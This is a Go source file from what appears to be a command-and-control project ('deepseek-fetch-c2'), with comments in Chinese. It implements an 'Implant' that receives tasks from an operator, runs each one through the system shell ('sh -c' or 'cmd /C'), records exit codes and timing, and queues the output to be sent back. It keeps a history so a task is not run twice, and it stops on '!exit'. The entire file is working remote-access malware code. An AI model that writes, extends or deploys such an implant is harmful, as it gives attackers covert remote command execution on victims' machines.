package main

import (
	"bytes"
	"context"
	"encoding/base64"
	"fmt"
	"os/exec"
	"runtime"
	"time"

	"deepseek-fetch-c2/internal/proto"
)

// handleTask 执行/接续一个任务；返回 false 表示收到 !exit 要求退出。
func (im *Implant) handleTask(task *proto.Task) bool {
	if task == nil || task.ID == "" || task.Cmd == "" {
		im.PendingTask = nil
		im.saveState()
		return true
	}
	tid, cmd := task.ID, task.Cmd

	// 同一 task 重投：不重复执行，只重发已存结果
	if b64, ok := im.History[tid]; ok {
		fmt.Printf("[*] 任务 %s 已执行过(重投), 重发已有结果\n", tid)
		if raw, err := base64.RawURLEncoding.DecodeString(b64); err == nil {
			im.enqueueResult(tid, raw)
		}
		im.PendingTask = nil
		im.saveState()
		return true
	}

	fmt.Printf("[*] 执行任务 %s: %s\n", tid, cmd)
	if cmd == "!exit" {
		fmt.Println("[*] !exit -> 停止 implant")
		im.enqueueResult(tid, []byte("exit ok\n"))
		im.PendingTask = nil
		im.saveState()
		return false
	}
	out := im.runCommand(cmd)
	fmt.Printf("[*] 输出 %d 字节, 入队回传\n", len(out))
	im.enqueueResult(tid, out)
	im.PendingTask = nil
	im.saveState()
	return true
}

// runCommand 用系统 shell 执行命令并附带 rc/耗时元信息。
func (im *Implant) runCommand(cmdStr string) []byte {
	ctx, cancel := context.WithTimeout(context.Background(),
		time.Duration(im.TimeoutSec)*time.Second)
	defer cancel()

	var cmd *exec.Cmd
	if runtime.GOOS == "windows" {
		cmd = exec.CommandContext(ctx, "cmd", "/C", cmdStr)
	} else {
		cmd = exec.CommandContext(ctx, "sh", "-c", cmdStr)
	}
	var stdout, stderr bytes.Buffer
	cmd.Stdout = &stdout
	cmd.Stderr = &stderr

	start := time.Now()
	err := cmd.Run()
	rc := 0
	var out []byte
	switch {
	case ctx.Err() == context.DeadlineExceeded:
		rc = -9
		out = []byte(fmt.Sprintf("[timeout after %ds]", im.TimeoutSec))
	case err != nil:
		if ee, ok := err.(*exec.ExitError); ok {
			rc = ee.ExitCode()
		} else {
			rc = 1
			stderr.WriteString(err.Error())
		}
		out = append(out, stdout.Bytes()...)
		if stderr.Len() > 0 {
			out = append(out, []byte("\n[stderr]\n")...)
			out = append(out, stderr.Bytes()...)
		}
	default:
		out = append(out, stdout.Bytes()...)
		if stderr.Len() > 0 {
			out = append(out, []byte("\n[stderr]\n")...)
			out = append(out, stderr.Bytes()...)
		}
	}
	meta := fmt.Sprintf("\n[rc=%d dur=%.2fs]\n", rc, time.Since(start).Seconds())
	return append(out, []byte(meta)...)
}
